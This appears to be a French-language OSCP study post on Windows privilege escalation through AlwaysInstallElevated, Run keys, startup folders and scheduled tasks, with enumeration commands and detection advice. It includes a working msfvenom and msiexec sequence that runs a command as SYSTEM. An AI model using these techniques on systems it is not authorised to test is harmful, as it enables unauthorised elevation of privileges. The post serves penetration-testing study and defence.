---
lang: fr
title: "Windows : installeurs, programmes au démarrage et tâches planifiées"
permalink: /posts/windows-installers-autoruns-and-tasks/
date: 2026-12-27 13:50:00 +0100
categories: [OSCP Notes, Privilege Escalation]
tags: [oscp, windows, privilege-escalation, alwaysinstallelevated]
description: "Trois choses que Windows lance pour quelqu'un d'autre, comment vérifier que vous les contrôlez, et que penser de winPEAS."
---

## Quand l'utiliser

Après avoir vérifié les [privilèges de jeton](/posts/windows-token-privileges/) et les [services](/posts/windows-service-misconfigurations/). L'idée est la même : trouver quelque chose qu'un autre compte exécute, et que vous pouvez modifier.

## Commandes rapides

Installeurs : **les deux** valeurs doivent être à `0x1`.

```bat
reg query HKLM\SOFTWARE\Policies\Microsoft\Windows\Installer /v AlwaysInstallElevated
reg query HKCU\SOFTWARE\Policies\Microsoft\Windows\Installer /v AlwaysInstallElevated
```

Programmes lancés à l'ouverture de session, puis permissions du fichier :

```bat
reg query HKLM\SOFTWARE\Microsoft\Windows\CurrentVersion\Run
dir "C:\ProgramData\Microsoft\Windows\Start Menu\Programs\Startup"
icacls "C:\Program Files\App\agent.exe"
```

Tâches planifiées hors celles de Windows :

```powershell
Get-ScheduledTask | Where-Object { $_.TaskPath -notlike '\Microsoft\*' } | ForEach-Object {
  [pscustomobject]@{
    Name = $_.TaskName
    User = $_.Principal.UserId
    Run  = ($_.Actions | ForEach-Object { "$($_.Execute) $($_.Arguments)" }) -join '; '
  }
} | Format-List
```

## Comment ça marche

| Vecteur | Tourne sous | Quand |
|---|---|---|
| `AlwaysInstallElevated` | SYSTEM | tout de suite |
| tâche planifiée | le compte de la tâche | à l'heure prévue |
| clé `Run`, dossier de démarrage | **la personne qui ouvre la session** | à sa prochaine connexion |

### AlwaysInstallElevated

Cette stratégie demande à Windows Installer d'installer tous les paquets en SYSTEM, quel que soit celui qui les lance. N'importe quel paquet convient :

```bash
msfvenom -p windows/x64/exec CMD='cmd.exe /c whoami > C:\Windows\Temp\proof.txt' -f msi -o check.msi
```

```bat
msiexec /quiet /qn /i C:\Users\Public\check.msi
type C:\Windows\Temp\proof.txt
```

Si le fichier contient `nt authority\system`, le constat est prouvé. Un paquet qui ajoute un compte ou ouvre une session laisse plus de traces, et sert rarement au rapport.

### Tâches et programmes au démarrage

Vérifiez trois choses, dans cet ordre :

1. **Qui l'exécute ?** Si c'est vous, il n'y a rien à gagner.
2. **Pouvez-vous écrire ?** Dans `icacls`, cherchez `(F)`, `(M)` ou `(W)` à côté de `Users`, `Everyone`, `Authenticated Users` ou de votre compte. Regardez le fichier, puis son dossier.
3. **Quand s'exécute-t-il ?** Une action à la connexion de l'administrateur peut ne jamais venir pendant un test.

Un script lancé par une tâche compte autant que le programme : `powershell.exe` est protégé, `C:\Scripts\backup.ps1` ne l'est peut-être pas.

### Lire winPEAS

| Mérite l'attention | Souvent une perte de temps |
|---|---|
| un fichier où vous pouvez écrire, exécuté par quelqu'un d'autre | les fichiers protégés de Windows |
| des mots de passe dans le registre ou l'historique PowerShell | des identifiants vides ou masqués |
| des logiciels hors de `C:\Windows` | la liste des correctifs absents, prise seule |

Confirmez toujours à la main avec `icacls` ou `reg query` avant de croire une ligne rouge.

## Erreurs fréquentes

- **Une seule valeur `AlwaysInstallElevated`.** Il faut les deux, pour la machine et pour l'utilisateur.
- **Un accès refusé dans une session WinRM.** `msiexec` et `Get-ScheduledTask` peuvent y échouer. Essayez depuis un autre type de session.
- **Remplacer un fichier sans copie.** Gardez l'original et restaurez-le.
- **Un paquet 32 bits sur un système 64 bits, ou l'inverse.** Si rien ne se passe, changez d'architecture.

## Détection et atténuation

- Désactiver `AlwaysInstallElevated` dans les deux stratégies : déployer les logiciels avec un outil de gestion.
- Placer les scripts et programmes lancés par des tâches dans des dossiers où seuls les administrateurs peuvent écrire.
- Donner à chaque tâche le compte le moins puissant possible, pas SYSTEM par défaut.
- Suivre les événements 4698 et 4702 (tâche créée, modifiée), les changements des clés `Run` (Sysmon 13), et `msiexec` lancé par un utilisateur standard depuis un dossier temporaire.

## Références

- [AlwaysInstallElevated (Microsoft)](https://learn.microsoft.com/windows/win32/msi/alwaysinstallelevated)
- [MITRE ATT&CK T1053.005 : Scheduled Task](https://attack.mitre.org/techniques/T1053/005/)
- [MITRE ATT&CK T1547.001 : Registry Run Keys and Startup Folder](https://attack.mitre.org/techniques/T1547/001/)
